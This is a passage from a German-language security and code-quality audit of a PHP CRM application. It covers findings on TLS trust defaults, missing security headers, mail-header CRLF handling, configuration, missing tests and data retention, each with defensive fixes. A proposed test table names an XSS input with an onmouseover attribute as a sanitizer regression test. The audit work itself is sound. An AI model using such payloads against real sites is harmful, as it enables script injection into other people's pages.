- **Komponente:** `extractRecordId()`
- **Aufwand:** Gering

#### Beschreibung

Dieselbe Whitelist-Lücke wie in FINDING-007 bedeutet, dass die meisten Tabellen außerhalb von
`offers`/`customers`/`users`/`role` **kein sauberes Vorher-/Nachher-Feld-Diff** erhalten, sondern in
den generischen `technical_bulk_change`-Zweig fallen. Verifiziert per Grep: 45+
`UPDATE ... WHERE id=:xxx_id`-Statements außerhalb des Whitelist-Musters allein in
`public/index.php` (z. B. `:lead_id`, `:line_id`, `:request_id`, `:uid`).

#### Auswirkung

Für diese Tabellen kann die im System vorhandene Rollback-Funktion (`Audit::restore()`, benötigt
`before_data`) nichts wiederherstellen; das Change-Log zeigt einen unlesbaren
"technical_bulk_change"-Eintrag mit roher SQL statt eines nachvollziehbaren Feld-Diffs — der
eigentliche Zweck der Audit-Funktion ist für einen großen Teil der Mutationen ausgehebelt.

#### Empfehlung

Parametererkennung in `extractRecordId()` verallgemeinern (jeden `:xxx_id`/`:id`-suffixierten Key
erkennen, oder Aufrufer verpflichten, konsequent einen kanonischen `:id`-Alias zu binden), statt
einer kurzen festen Liste.

#### Abhängigkeiten und Risiken

Sollte gemeinsam mit FINDING-007 behoben werden, da beide denselben Fallback-Pfad betreffen.

---

### FINDING-019: Kein `composer.lock` — Abhängigkeitsversionen nicht reproduzierbar gepinnt

- **Kategorie:** Sicherheit / Wartbarkeit
- **Schweregrad:** Mittel
- **Status:** Behoben (18.07.2026)
- **Datei:** `composer.json` (Projektroot)
- **Komponente:** Abhängigkeitsverwaltung
- **Aufwand:** Sehr gering

#### Beschreibung

`composer.json` verwendet Caret-Bereiche (`^11.3`, `^5.0`, `^8.2.5`); es existiert keine
`composer.lock`. Ein frischer `composer install` ohne bereits vorhandenes `vendor/` könnte andere
(ungeprüfte) Abhängigkeitsversionen auflösen als die aktuell produktiv laufenden. Mildernd:
`vendor/` (888 Dateien) ist selbst in Git versioniert, sodass der tatsächlich laufende Code
nachvollziehbar ist — das ist aber nicht der vorgesehene Composer-Mechanismus und fragil
(versehentliches `composer update` ohne Lock-Datei-Disziplin könnte still Abhängigkeiten
hochziehen). `vendor/.DS_Store` und `vendor/bacon/.DS_Store` sind ebenfalls versioniert — Indiz für
Ad-hoc-Pflege statt bewusstem Prozess.

#### Empfehlung

`composer.lock` erzeugen und versionieren; bewusst entscheiden, ob `vendor/` weiterhin versioniert
werden soll (falls ja: Prozess etablieren, es synchron zur Lock-Datei zu halten; falls nein:
`.gitignore`-Eintrag + CI-Installationsschritt).

#### Umsetzung

Die Lockdatei wurde aus dem bestehenden Paketstand erzeugt und stimmt für alle 15 Pakete exakt mit
`vendor/composer/installed.json` überein. `vendor/` bleibt bis zu einer separaten Umstellung des
Deployments versioniert und muss bei Abhängigkeitsänderungen synchron zur Lockdatei aktualisiert werden.

#### Beispielcode

```bash
composer update --lock  # einmalig, um aktuelle vendor/-Versionen als Lock festzuschreiben
git add composer.lock
```

---

### FINDING-020: MSSQL-Verbindung vertraut standardmäßig unbekannten TLS-Zertifikaten

- **Kategorie:** Sicherheit
- **Schweregrad:** Mittel
- **Status:** Bestätigt
- **Datei:** `app/External/MssqlContacts.php:34,56`
- **Komponente:** MSSQL-Verbindungsaufbau (externes CRM)
- **Aufwand:** Gering (Code) / Mittel (Zertifikat/CA-Einrichtung)

#### Beschreibung

```php
'trust_server_certificate' => (string)Env::get('MSSQL_CONTACTS_TRUST_SERVER_CERTIFICATE', 'yes'),
...
$dsn = 'sqlsrv:Server='.$server.';Database='.$db.';Encrypt='.$encrypt.';TrustServerCertificate='.$trust;
```

Fehlt die Env-Variable, ist der Code-Default `'yes'` — verschlüsselt, aber unauthentifiziert
(Server-Identität wird nie geprüft). Die aktuelle `.env` setzt diesen Wert ebenfalls explizit auf
`yes`.

#### Auswirkung

Ein Angreifer mit Netzwerk-Position zwischen Anwendungsserver und MSSQL-Host (kompromittiertes DNS,
ARP-Spoofing im Hosting-Netz, bösartiger Proxy) kann die Verbindung zum externen CRM mit einem
beliebigen selbstsignierten Zertifikat abfangen/manipulieren (CWE-295).

#### Empfehlung

Code-Default auf `'no'` ändern; `'yes'` nur als expliziten, dokumentierten Opt-out zulassen.
Idealerweise das MSSQL-Serverzertifikat/die CA korrekt einrichten und `TrustServerCertificate`
vollständig deaktivieren.

---

### FINDING-021: Keine zentralen, konsistenten Security-Header

- **Kategorie:** Sicherheit
- **Schweregrad:** Mittel
- **Status:** Bestätigt
- **Datei:** projektweit (kein zentraler Ort)
- **Komponente:** HTTP-Response-Header
- **Aufwand:** Gering

#### Beschreibung

`X-Content-Type-Options: nosniff` wird an über einem Dutzend Einzelstellen ad hoc gesetzt (z. B.
`public/index.php:206,12141,13035,...`), aber es gibt **keine** zentrale, für alle HTML-Antworten
geltende Policy für `X-Frame-Options`, `Content-Security-Policy`, `Strict-Transport-Security` oder
`Permissions-Policy`. Dieser Punkt ist in `_docs/security-risiken.md`, Punkt 8, bereits als "Hoch"
dokumentiert und dort weiterhin als "offen" markiert — durch dieses Audit bestätigt.

#### Auswirkung

Fehlender Clickjacking-Schutz (`X-Frame-Options`/`frame-ancestors`), kein zusätzliches
XSS-Netz durch CSP (relevant besonders in Kombination mit FINDING-001), keine erzwungene HTTPS-
Weiterleitung über HSTS.

#### Empfehlung

Zentral im Frontcontroller (`public/index.php`, vor jeder Ausgabe) bzw. in `Layout.php` setzen:

```php
header('X-Frame-Options: SAMEORIGIN');
header('X-Content-Type-Options: nosniff');
header('Referrer-Policy: strict-origin-when-cross-origin');
header('Permissions-Policy: camera=(), microphone=(), geolocation=()');
if (!empty($_SERVER['HTTPS'])) {
    header('Strict-Transport-Security: max-age=31536000; includeSubDomains');
}
```

CSP vorsichtig einführen, zunächst `Content-Security-Policy-Report-Only`.

---

### FINDING-022: Schwache referenzielle Integrität — nur 21 von 239 Migrationen mit `FOREIGN KEY`

- **Kategorie:** Datenintegrität / Architektur
- **Schweregrad:** Mittel
- **Status:** Bestätigt
- **Datei:** `_database/migrations/*.sql`
- **Komponente:** Datenbankschema
- **Aufwand:** Hoch (nachträgliche Einführung von FKs in einer produktiven, historisch gewachsenen DB ist riskant)

#### Beschreibung

Von 239 Migrationsdateien mit insgesamt 146 `CREATE TABLE`-Anweisungen enthalten nur 21 ein
`FOREIGN KEY`. Beziehungen wie `customer_id`, `offer_id`, `user_id` in Dutzenden Tabellen werden fast
ausschließlich durch Anwendungslogik, nicht durch die Datenbank selbst, durchgesetzt.

#### Auswirkung

Über die Zeit reales Risiko verwaister Datensätze (z. B. gelöschter Kunde, dessen Angebote/Adressen
bestehen bleiben) ohne Datenbank-seitige Garantie. Kein akuter Sicherheitsbefund, aber ein
Datenqualitäts-/Integritätsrisiko, das mit wachsendem Datenbestand zunimmt.

#### Empfehlung

Für neue Tabellen `FOREIGN KEY`-Constraints verbindlich machen (Code-Review-Kriterium). Für
Bestandstabellen schrittweise per Skript verwaiste Datensätze identifizieren, bevor FKs
nachträglich ergänzt werden (nicht pauschal automatisiert durchführen — siehe Aufwand "Hoch").

---

### FINDING-023: Mail-Header-Konstruktion ohne zentrale CRLF-Bereinigung

- **Kategorie:** Sicherheit
- **Schweregrad:** Mittel
- **Status:** Behoben (18.07.2026)
- **Datei:** `public/index.php:1842-1846` (`wenzel_mail_build_multi_mime`), 23748–23750
- **Komponente:** Mail-Versand (PHP `mail()`, SMTP, Microsoft-Graph-Pfad)
- **Aufwand:** Gering

#### Beschreibung

`Reply-To`, `Cc`, `Bcc`-Header werden per direkter String-Konkatenation gebaut
(`$headers[]='Reply-To: '.$replyTo;` usw.) ohne CRLF-Filterung an dieser Stelle selbst. Die
Anwendung validiert E-Mail-Adressen an sehr vielen Aufrufstellen konsequent mit
`filter_var($email, FILTER_VALIDATE_EMAIL)` (über 25 Fundstellen verifiziert), was
Kontrollzeichen in gültigen Adressen inhärent ausschließt — das mindert das Risiko stark. Es fehlt
aber eine **zentrale** Absicherung direkt in `wenzel_mail_build_multi_mime()` selbst, die nicht von
der Disziplin aller aufrufenden Stellen abhängig ist. Dieser Punkt deckt sich mit
`_docs/security-risiken.md`, Punkt 12, dort weiterhin "offen".

#### Auswirkung

Sollte irgendeine (aktuelle oder künftige) Aufrufstelle einen `cc`/`bcc`/`replyTo`-Wert ohne
vorherige `FILTER_VALIDATE_EMAIL`-Prüfung übergeben, wäre Header-Injection (zusätzliche
Empfänger/Header) möglich.

#### Empfehlung

In `wenzel_mail_build_multi_mime()` selbst zentral CR/LF aus allen Header-Werten entfernen, unabhängig
von der Disziplin der Aufrufer (Defense in Depth).

#### Umsetzung

Eine zentrale CR/LF-Bereinigung schützt den MIME-Builder und den gemeinsamen Versandweg für PHP
`mail()`, SMTP und Microsoft Graph. Ein Regressionstest deckt alle relevanten Headerfelder ab.

#### Beispielcode

```php
$stripCrlf = static fn(string $v): string => str_replace(["\r", "\n"], '', $v);
$headers[] = 'Reply-To: ' . $stripCrlf($replyTo);
```

---

### FINDING-024: `APP_DEBUG` wird nirgends gelesen; `display_errors` nicht global erzwungen

- **Kategorie:** Sicherheit / Konfiguration
- **Schweregrad:** Mittel
- **Status:** Bestätigt
- **Datei:** `.env` (Definition), gesamtes `public/index.php` (fehlende Nutzung)
- **Komponente:** Fehlerausgabe-Konfiguration
- **Aufwand:** Gering

#### Beschreibung

`.env` definiert `APP_DEBUG=false`, aber projektweite Suche (`grep -rn "APP_DEBUG"`) findet
**keine** einzige Stelle, die diesen Wert liest. `display_errors`/`error_reporting` werden im
Hauptmonolithen nur an zwei sehr spezifischen Routen (Zeilen 6286, 46797) explizit deaktiviert, nicht
global am Dateianfang — anders als in `public/admin/_direct_bootstrap.php`, das dies konsequent für
alle Wrapper-Routen tut. Das tatsächliche Verhalten im restlichen Monolithen hängt somit vom
Hosting-`php.ini` ab, nicht von einer expliziten Anwendungsentscheidung.

#### Auswirkung

Inkonsistentes Verhalten zwischen den "neuen" Wrapper-Routen (immer `display_errors=0`) und dem
Hauptmonolithen (abhängig von Serverkonfiguration). In Kombination mit einer Fehlkonfiguration auf
Serverebene könnten unbehandelte Fehler PHP-Stacktraces mit Dateipfaden/Codeausschnitten direkt an
Nutzer ausliefern.

#### Empfehlung

`APP_DEBUG` tatsächlich auswerten und global am Anfang von `public/index.php` konsistent
`ini_set('display_errors', APP_DEBUG ? '1' : '0')` setzen (analog zu `_direct_bootstrap.php`), statt
sich implizit auf serverseitige `php.ini`-Defaults zu verlassen.

---

### FINDING-025: Fehlender CLI-Schutz bei 3 von 5 Diagnoseskripten unter `tools/`

- **Kategorie:** Sicherheit
- **Schweregrad:** Mittel
- **Status:** Bestätigt
- **Datei:** `tools/design-system-audit.php`, `tools/graphics-guidelines-check.php`, `tools/phase2-structure-check.php`
- **Komponente:** Entwickler-/CI-Diagnosewerkzeuge
- **Aufwand:** Sehr gering

#### Beschreibung

`tools/check-mssql-drivers.php` und `tools/remote-db-structure.php` beginnen jeweils mit
`if (PHP_SAPI !== 'cli') { http_response_code(403); ... exit; }`. Die drei genannten Skripte haben
diesen Schutz nicht. Sie leaken keine Geheimnisse (sie prüfen CSS-/PHP-Musterkonformität und geben
Dateipfade/Regelverstöße aus), sind aber inkonsistent zu den übrigen `tools/`-Skripten und würden im
selben "Document-Root = Projektverzeichnis"-Szenario wie FINDING-003 über HTTP ausführbar.

#### Empfehlung

Denselben `PHP_SAPI !== 'cli'`-Schutz ergänzen, konsistent zu den zwei bereits geschützten Skripten.

---

## 9. Programmierlogik und funktionale Fehler

Im Rahmen dieses Audits wurde keine gezielte, breite Fachlogik-Prüfung außerhalb der
sicherheitsrelevanten Pfade durchgeführt (Fokus lag auf Sicherheit, Architektur und Codequalität,
siehe Abschnitt 2/3). Folgende funktionale Beobachtungen ergaben sich als Nebenbefund der
Sicherheitsprüfung:

### FINDING-026: Kein automatischer Retry/Backoff bei transienten MSSQL-Job-Fehlern

- **Kategorie:** Logik
- **Schweregrad:** Niedrig
- **Status:** Bestätigt
- **Datei:** `app/Services/MssqlAddressJobService.php`, Methoden `processNext()`/`fail()`
- **Komponente:** MSSQL-Adressabgleich-Warteschlange
- **Aufwand:** Mittel

#### Beschreibung

Wirft `MssqlContacts::pdo()` oder ein `compareAddresses()`/`fillMissingAddressData()`-Aufruf eine
Exception (z. B. ein transienter Netzwerkfehler), wird der Job dauerhaft als `status='failed'`
markiert (Zeile 341–343) — es gibt keinen geplanten Retry. Der einzige Selbstheilungsmechanismus ist
das Zurücksetzen von Jobs, die länger als 30 Minuten in `status='running'` hängen (Zeile 107) — das
ist Stale-Lock-Recovery, kein Retry-mit-Backoff für tatsächlich fehlgeschlagene Jobs.

#### Auswirkung

Ein kurzer MSSQL-Ausfall während eines Bulk-`bulk_fill_missing`-Laufs lässt den Batch dauerhaft im
Status `failed`, bis ein Mensch ihn manuell über die UI neu anstößt — betrieblich unschön, aber kein
Datenverlust (Zustand bleibt transaktional konsistent).

#### Empfehlung

Fehlgeschlagene Jobs mit begrenzter Anzahl an Retries und Backoff automatisch erneut versuchen, oder
zumindest MSSQL-Konnektivitätsfehler prominent im Dashboard sichtbar machen, damit Betreiber
reagieren.

---

### FINDING-027: `Env::get()` Operator-Präzedenz-Falle bei leeren String-Werten

- **Kategorie:** Logik
- **Schweregrad:** Niedrig
- **Status:** Bestätigt
- **Datei:** `app/Core/Env.php:29`
- **Komponente:** `Env::get()`
- **Aufwand:** Sehr gering

#### Beschreibung

```php
return self::$values[$key] ?? $_ENV[$key] ?? getenv($key) ?: $default;
```

`?:` behandelt einen leeren String als falsy — ein bewusst leer gesetzter Env-Wert
(`SOME_KEY=` in `.env`) wird still durch `$default` ersetzt statt als `''` zurückgegeben. Geringe
Auswirkung für die aktuelle Nutzung (z. B. ist der `DB_PASSWORD`-Default ebenfalls `''`), aber ein
Korrektheitsproblem.

#### Empfehlung

```php
$fromEnvFn = getenv($key);
return self::$values[$key] ?? $_ENV[$key] ?? ($fromEnvFn !== false ? $fromEnvFn : $default);
```

---

### FINDING-028: Doppelte Migrationsnummern

- **Kategorie:** Logik / Betrieb
- **Schweregrad:** Niedrig
- **Status:** Bestätigt
- **Datei:** `_database/migrations/`
- **Komponente:** Migrationsdateien
- **Aufwand:** Gering

#### Beschreibung

Mehrere Nummernpräfixe existieren doppelt, u. a. `019_*` (zwei Dateien), `064_*`, `094_*`, `095_*`,
`096_*`, `097_*`, `098_*`, `099_*`, `110_*` (jeweils zwei bis drei Dateien), `181_*`. Da kein
Migration-Runner existiert (siehe Abschnitt 20) und die meisten Migrationen idempotentes
`IF NOT EXISTS`/`ON DUPLICATE KEY`-DDL verwenden, führt das aktuell vermutlich nicht zu
Ausführungsfehlern — es zeigt aber, dass das Verzeichnis nicht strikt geordnet/verwaltet wird und
nicht ungeprüft als "garantiert idempotent in jeder Reihenfolge" angenommen werden sollte.

#### Empfehlung

Vor Einführung eines Migration-Runners (siehe FINDING-032/Roadmap Phase 9) Nummern konsolidieren
bzw. eine strikt monoton wachsende, kollisionsfreie Nummerierung erzwingen.

---

## 10. Codequalität

Die neue Schicht unter `app/*` ist durchgängig sauber strukturiert: klare Klassenverantwortung,
konsistente Typisierung (`declare(strict_types=1)` durchgängig verifiziert in den geprüften
Dateien), sinnvolle Methodennamen, keine großflächige Duplikation gefunden.

Der Monolith `public/index.php` weicht davon stark ab: extrem dichte Einzeiler (mehrere hundert
Zeichen pro Zeile durch fehlende Zeilenumbrüche in verschachtelten `if`/HTML/SQL-Konstrukten, siehe
z. B. die im Rahmen von FINDING-023 zitierten Zeilen), Vermischung von SQL, HTML-Ausgabe und
Fachlogik in denselben Funktionsblöcken, ~1.829 Funktionsdefinitionen in einer einzigen Datei. Das
Team hat dies selbst korrekt als Hauptproblem identifiziert (`_docs/struktur-roadmap.md`) und einen
sinnvollen, schrittweisen Migrationsplan aufgesetzt — siehe Abschnitt 5/21.

**FINDING-029 (Wartbarkeit/Codequalität, Niedrig, Bestätigt):** Legacy-Routenblöcke, die bereits
durch neue Controller ersetzt wurden, sind nicht entfernt worden. Konkret verifiziert: Die
`/admin/customer-contacts*`-Blöcke in `public/index.php` (Zeilen 16571–16689+) sind funktional
nahezu identisch zu `App\Http\Controller\CustomerContactController`, werden aber nie erreicht, da
der Phase-3-Router bereits vorher `exit`et. Das bedeutet ca. 250+ Zeilen toten, aber weiterhin
mitgepflegten Code — und ein strukturelles Risiko, dass zukünftige Fixes (z. B. eine
Berechtigungskorrektur) nur in einer der beiden Implementierungen landen und stillschweigend
divergieren. **Empfehlung:** Legacy-Blöcke aktiv migrierter Routen konsequent löschen statt nur
"totlaufen" zu lassen; optional ein CI-Skript, das `$path ===`-Blöcke gegen bereits registrierte
Phase-3-Routen abgleicht und Duplikate meldet. **Aufwand:** Gering pro Route, aber viele Routen
betroffen — schrittweise im Rahmen der laufenden Migration abarbeitbar.

---

## 11. Wartbarkeit

Größtes Wartbarkeitsrisiko ist unverändert der 59.715-Zeilen-Monolith (siehe Abschnitt 5, 10). Die
laufende Strangler-Fig-Migration (`_docs/struktur-roadmap.md`) ist der richtige Ansatz und zeigt
bereits reale Fortschritte (RouteDistance, ReferenceDataTools, Revenue, mehrere Settings-Bereiche
sind vollständig migriert). Empfehlung: Tempo und Priorisierung der Roadmap beibehalten, mit
besonderem Fokus auf den Angebots-Bereich (Phase 5 der Roadmap), da dieser laut Team selbst "fachlich
zentral und groß" ist und damit das größte kumulierte Risiko trägt.

Ein zweiter, unabhängiger Wartbarkeitsfaktor: **288 einzelne Versions-READMEs** unter `_readme/`
(`README_v1353_...md`, `v596_installation.md`, …) statt eines einzigen, aktuell gehaltenen
Änderungsprotokolls, sowie laut Roadmap mehrfach vorhandene, nur durch Versionsnummer im Dateinamen
unterschiedene JS-Dateien (`lead-detail-workspace-v1440.js`, `-v1441.js`, `-v1442.js`). Das Team hat
dies bereits als Phase 8 der eigenen Roadmap korrekt adressiert.

---

## 12. Erweiterbarkeit und Zukunftssicherheit

Neue Features können bereits sauber in der Zielstruktur (Router → Controller → Service → View)
entstehen, wie die migrierten Bereiche zeigen. PHP 8.3+ und die drei extern deklarierten
Abhängigkeiten (mpdf 8.3.1, endroid/qr-code 5.1.0, otphp 11.5.0) sind aktuell und ohne bekannte
kritische Schwachstellen zum Prüfzeitpunkt. Haupt-Bremsklotz für Zukunftssicherheit ist nicht die
Technologiewahl, sondern das Fehlen eines Sicherheitsnetzes (keine Tests, kein CI, siehe Abschnitt 18)
für die anstehenden Refactoring-Phasen der eigenen Roadmap — ohne automatisierte Regressionstests ist
jede Migration eines weiteren Monolith-Bereichs mit erhöhtem manuellem Prüfaufwand und Risiko
verbunden.

---

## 13. Sprach- und Framework-Best-Practices

- `declare(strict_types=1)` konsistent in den geprüften `app/*`-Dateien; im Monolithen ebenfalls am
  Dateianfang gesetzt.
- PDO wird korrekt mit `PDO::ATTR_EMULATE_PREPARES => false` und
  `PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION` konfiguriert (`app/Core/Database.php`) — moderner,
  empfohlener Standard.
- `password_hash()`/`PASSWORD_DEFAULT` durchgängig statt veralteter Hashfunktionen — kein `md5()`/
  `sha1()` für sicherheitsrelevante Zwecke gefunden (alle Vorkommen sind Cache-Keys/Referenz-IDs).
- Kein eigenes Framework, aber auch keine gefährlichen Eigenimplementierungen sicherheitskritischer
  Primitiven mit Ausnahme der bewusst und sorgfältig selbst gebauten WebAuthn-/CBOR-Schicht — dort
  ist die Eigenimplementierung nachvollziehbar begründet (kein geeignetes schlankes PHP-Paket) und
  wurde als korrekt spezifikationskonform bewertet (siehe Abschnitt 8, positive Aspekte).
- **FINDING-030 (Niedrig, Bestätigt):** `app/Auth/Auth.php:146,169-170` verwendet doppelte
  Anführungszeichen als String-Literale in SQL (`LOWER(r.code) = "sysadmin"`), was unter MySQL-
  Standardeinstellungen korrekt funktioniert, bei aktiviertem `ANSI_QUOTES`-SQL-Modus aber als
  Bezeichner statt als String interpretiert würde und die Query fehlschlagen ließe (fail-closed,
  keine Sicherheitslücke, aber ein Portabilitäts-/Robustheitsrisiko). Gleiches Muster durchgängig im
  gesamten Projekt. **Empfehlung:** projektweit auf einfache Anführungszeichen für SQL-String-
  Literale umstellen (Style-Konvention, kein akuter Fix nötig, solange `ANSI_QUOTES` nie aktiviert
  wird).

---

## 14. Performance

Keine systematische Lasttest-/Profiling-Prüfung möglich (siehe Abschnitt 3). Aus den geprüften
Stichproben:

- Kein Hinweis auf klassische N+1-Muster in den geprüften Controllern/Services gefunden.
- `LIMIT`/`OFFSET`-Werte werden konsequent `(int)`-gecastet und begrenzt, bevor sie in SQL
  interpoliert werden.
- Freitextsuchen laufen über parametrisierte `LIKE`-Queries mit Named Placeholders — keine
  Auffälligkeiten bei Stichproben.
- Die Laufzeit-Schema-Selbstheilung (`db_column_exists()`, `*_schema_ensure()`-Funktionen, siehe
  Abschnitt 20) führt bei bestimmten Admin-Seiten potenziell zu zusätzlichen `SHOW COLUMNS`/`ALTER
  TABLE`-Aufrufen im Request-Pfad — das ist primär ein Stabilitäts-/Betriebsrisiko (siehe
  Abschnitt 20), sekundär auch ein Performance-Thema bei sehr häufig aufgerufenen Seiten.

Keine belastbare quantitative Aussage zu tatsächlichen Antwortzeiten oder Datenbank-Last unter
Produktionsbedingungen möglich.

---

## 15. Datenbank und Datenintegrität

Siehe auch FINDING-018 (Audit-Fallback), FINDING-022 (fehlende FKs), FINDING-028 (doppelte
Migrationsnummern).

Positiv:
- Konsistentes `ENGINE=InnoDB DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_unicode_ci` in den geprüften
  Migrationen — korrekte Zeichensatzwahl für internationale/Umlaut-Daten.
- Ein dediziertes Rollen-/Berechtigungs- und Audit-Log-Schema (`roles`, `permissions`,
  `role_permissions`, `user_roles`, `audit_logs`, `change_logs`) existiert von Beginn an
  (`001_core.sql`), nicht nachträglich aufgesetzt.
- Mehrfachverarbeitung/Idempotenz bei Importen ist durch pro-Zeile-Transaktionen (siehe
  `Address0ImportAnalysisService`) sauber abgesichert (siehe Abschnitt 8, Services-Prüfung).

Negativ/offen: fehlende `FOREIGN KEY`-Constraints (FINDING-022), kein dedizierter Migration-Runner
(Abschnitt 20), Laufzeit-Schema-Reparaturen im Request-Pfad statt in kontrollierten Migrationen
(vom Team selbst in `_docs/security-risiken.md` Punkt 11 dokumentiert, weiterhin offen).

---

## 16. Datenschutz

Diese Anwendung verarbeitet personenbezogene Daten (Kunden-, Kontakt-, Lead-, Nutzerdaten,
E-Mail-Verkehr, teils Bonitäts-/interne Notizen). Datenschutzrechtlich relevante Beobachtungen,
getrennt von den rein technischen Sicherheitsfindings:

- **FINDING-004, FINDING-007, FINDING-012** haben neben der technischen Sicherheitsdimension auch
  eine datenschutzrechtliche: unautorisierter Zugriff auf interne Kundennotizen bzw. auf
  Zugangsdaten anderer Nutzer kann je nach Schutzbedarf meldepflichtige Vorfälle im Sinne der DSGVO
  darstellen, falls tatsächlich ausgenutzt.
- Der Audit-/Change-Log-Mechanismus speichert bewusst vollständige Vorher-/Nachher-Datensätze
  (`before_data`/`after_data`, inkl. personenbezogener Felder) — das ist für ein
  Änderungsnachvollzieh-Feature nachvollziehbar und sachlich begründet, sollte aber mit einer klaren
  Aufbewahrungsfrist versehen sein. **Keine Aufbewahrungsfrist/Löschroutine für `change_logs` oder
  `audit_logs` im Code gefunden** — beide Tabellen wachsen unbegrenzt. Dies wurde in diesem Audit
  nicht als eigenständiges Sicherheits-Finding geführt, ist aber datenschutzrechtlich zu bewerten
  (Speicherbegrenzungsgrundsatz).
- Keine Hinweise auf Testdaten mit echten Personendaten in den geprüften Seed-Dateien
  (`_database/seeds/001_seed.sql`, `002_create_admin_example.php` verwenden Platzhalter-/CLI-
  Parameter, keine hartkodierten echten Namen/E-Mails).
- Mandantentrennung ist architektonisch nicht vorgesehen (Single-Tenant-System für ein Unternehmen)
  — "jeder eingeloggte Mitarbeiter sieht potenziell alle Kunden" ist hier Design, kein Bug; die in
  Abschnitt 8 gefundenen Autorisierungslücken (fehlende *Rollen*-Prüfung) sind dennoch relevant, da
  sie über die im Unternehmen selbst beabsichtigte Rollenabstufung hinausgehen.

**Empfehlung:** Aufbewahrungsfrist/Archivierungs- oder Löschkonzept für `change_logs`/`audit_logs`
mit dem Datenschutzverantwortlichen klären und in einer künftigen Migration umsetzen (außerhalb des
engeren Scopes dieses technischen Audits, aber hier dokumentiert, da im Rahmen der Prüfung
aufgefallen).

---

## 17. Logging und Fehlerbehandlung

- Zentrale Audit-Klasse (`app/Core/Audit.php`) protokolliert Mutationen mit Vorher-/Nachher-Diff und
  redigiert (mit der in FINDING-007/018 beschriebenen Lücke) sensible Feldnamen.
- Fatale Fehler werden über `register_shutdown_function` sowohl im Hauptmonolithen (Zeile 142) als
  auch in `_direct_bootstrap.php` abgefangen und als generische 500-Seite ausgeliefert, mit
  serverseitigem `error_log()` — grundsätzlich guter Ansatz. FINDING-010 zeigt aber eine konkrete
  Ausnahme, bei der Detailinformationen doch an den Client durchsickern.
- Kein zentrales, strukturiertes Log-Format (z. B. JSON-Lines) für Anwendungsfehler gefunden — Fehler
  landen im PHP-Standard-`error_log()`, was Korrelation/Auswertung bei einem Vorfall erschwert.
- Kein Monitoring/Health-Check-Endpunkt im Projekt gefunden (kein `/health`, `/status` o. Ä.).
  **FINDING-031 (Betrieb, Niedrig, Bestätigt):** Ohne Health-Check-Endpunkt kann kein externes
  Monitoring (Uptime-Robot, Kubernetes-Liveness-Probe o. Ä.) den Anwendungszustand automatisiert
  prüfen, über reines HTTP-200-auf-Startseite hinaus. **Empfehlung:** einfachen `/health`-Endpunkt
  ergänzen, der DB-Erreichbarkeit prüft, ohne sensible Informationen preiszugeben.
- Retry-/Backoff-Strategien existieren nur punktuell (Stale-Lock-Recovery bei MSSQL-Jobs, siehe
  FINDING-026); kein einheitliches Muster für Drittsystem-Ausfälle (MSSQL, Microsoft Graph, VIES,
  Nominatim/OSRM).

---

## 18. Tests

**Kein Testverzeichnis, kein Testframework (kein PHPUnit, kein Pest, keine `tests/`-Struktur) im
gesamten Projekt gefunden.** `composer.json` enthält keinen `require-dev`-Block. Es existiert keine
CI-Konfiguration (kein `.github/workflows`, keine `.gitlab-ci.yml` o. Ä. im Repository).

**FINDING-032 (Testbarkeit, Hoch als struktureller Befund, Bestätigt):** Für ein produktiv
genutztes System dieser fachlichen Tiefe (Angebotskalkulation, Frachttarif-Matrizen, PDF-Erzeugung,
Berechtigungssystem, Zahlungskonditionen) bedeutet das Fehlen jeglicher automatisierter Tests, dass
jede Änderung — insbesondere jede der in diesem Audit empfohlenen Sicherheitskorrekturen — nur durch
manuelles Durchklicken verifiziert werden kann. Das erhöht Regressionsrisiko und Reaktionszeit bei
Bugfixes strukturell.

Konkrete Testvorschläge (Auswahl, nach Priorität):

| Zu testende Datei/Funktion | Testfall | Erwartetes Ergebnis | Priorität |
|---|---|---|---|
| `app/Helpers/helpers.php::editorjs_html()` | Payload `<b onmouseover="...">` als Eingabe | Ausgabe enthält kein `on*`-Attribut | Kritisch (Regressionsschutz für FINDING-001-Fix) |
| `app/Auth/Auth.php::isSuperadmin()/isSysadmin()` | Nutzer mit/ohne jeweilige Rolle | Korrekte true/false-Rückgabe je Rollenzuweisung | Hoch |
| `app/Auth/Totp.php::verify()` | Gültiger Code, abgelaufener Code, Code aus falschem Secret | Nur gültiger Code (im Zeitfenster) wird akzeptiert | Hoch |
| `app/Auth/WebAuthn.php` (Registrierung/Assertion) | Manipuliertes Origin, falscher RP-ID-Hash, wiederverwendete Challenge | Jeweils Ablehnung | Hoch |
| `app/Core/Audit.php::extractRecordId()`/`sanitizeAuditParams()` | UPDATE mit `:lead_id`, UPDATE mit `:hash`-Parameter (Passwort) | Korrekte Record-ID-Erkennung; `:hash` wird redigiert, nicht geloggt | Hoch (Regressionsschutz für FINDING-007/018) |
| `app/Http/Controller/LeadController.php::dispatch()` (Entry-Create/Comment) | Aufruf mit Nutzer, der nur `customers.view` hat | HTTP 403 / Zugriff verweigert | Hoch (Regressionsschutz für FINDING-005) |
| `app/Http/Controller/SignatureSettingsController.php::index()` | Aufruf ohne `settings.signatures`-Permission | HTTP 403 | Hoch (Regressionsschutz für FINDING-006) |
| `public/index.php` Route `/admin/offers/customer-internal-note` | Aufruf ohne `customers.view` | HTTP 403 statt Notiz-Inhalt | Hoch (Regressionsschutz für FINDING-004) |
| `app/External/MssqlContacts.php` (Verbindungsaufbau) | `TRUST_SERVER_CERTIFICATE=no` mit ungültigem Zertifikat | Verbindung schlägt fehl statt stillschweigend zu verbinden | Mittel |
| `app/Services/RevenueService.php::scanAndImport()` | Ein defektes Importfile in einem Batch aus mehreren Dateien | Andere Dateien werden trotzdem importiert, Fehler wird pro Datei protokolliert | Mittel |
| Login-Flow (`public/admin/login/*`) | 10 Fehlversuche hintereinander | Account/IP wird temporär gesperrt (nach Umsetzung FINDING-008) | Mittel |

Empfehlung: PHPUnit als `require-dev`-Abhängigkeit einführen, beginnend mit den oben genannten
sicherheitskritischen Fällen (kleinster Umfang mit größtem Nutzen), dann schrittweise pro migrierter
Roadmap-Phase (Abschnitt 5) begleitende Tests ergänzen — jede neu extrahierte Route/Service ist ein
natürlicher Zeitpunkt, den zugehörigen Test mit einzuführen.

---

## 19. Dokumentation

Ungewöhnlich für ein Projekt dieser Größe: **die interne Prozess- und Risikodokumentation ist
überdurchschnittlich gut** — `_docs/security-risiken.md` und `_docs/struktur-roadmap.md` sind
präzise, mit konkreten Prüfkriterien und Umsetzungsstatus versehen, und decken sich in weiten Teilen
mit den unabhängig in diesem Audit gefundenen Punkten. `docs/helpdesk/` bietet zudem
Endnutzer-Hilfeartikel mit Screenshots.

Was fehlt:
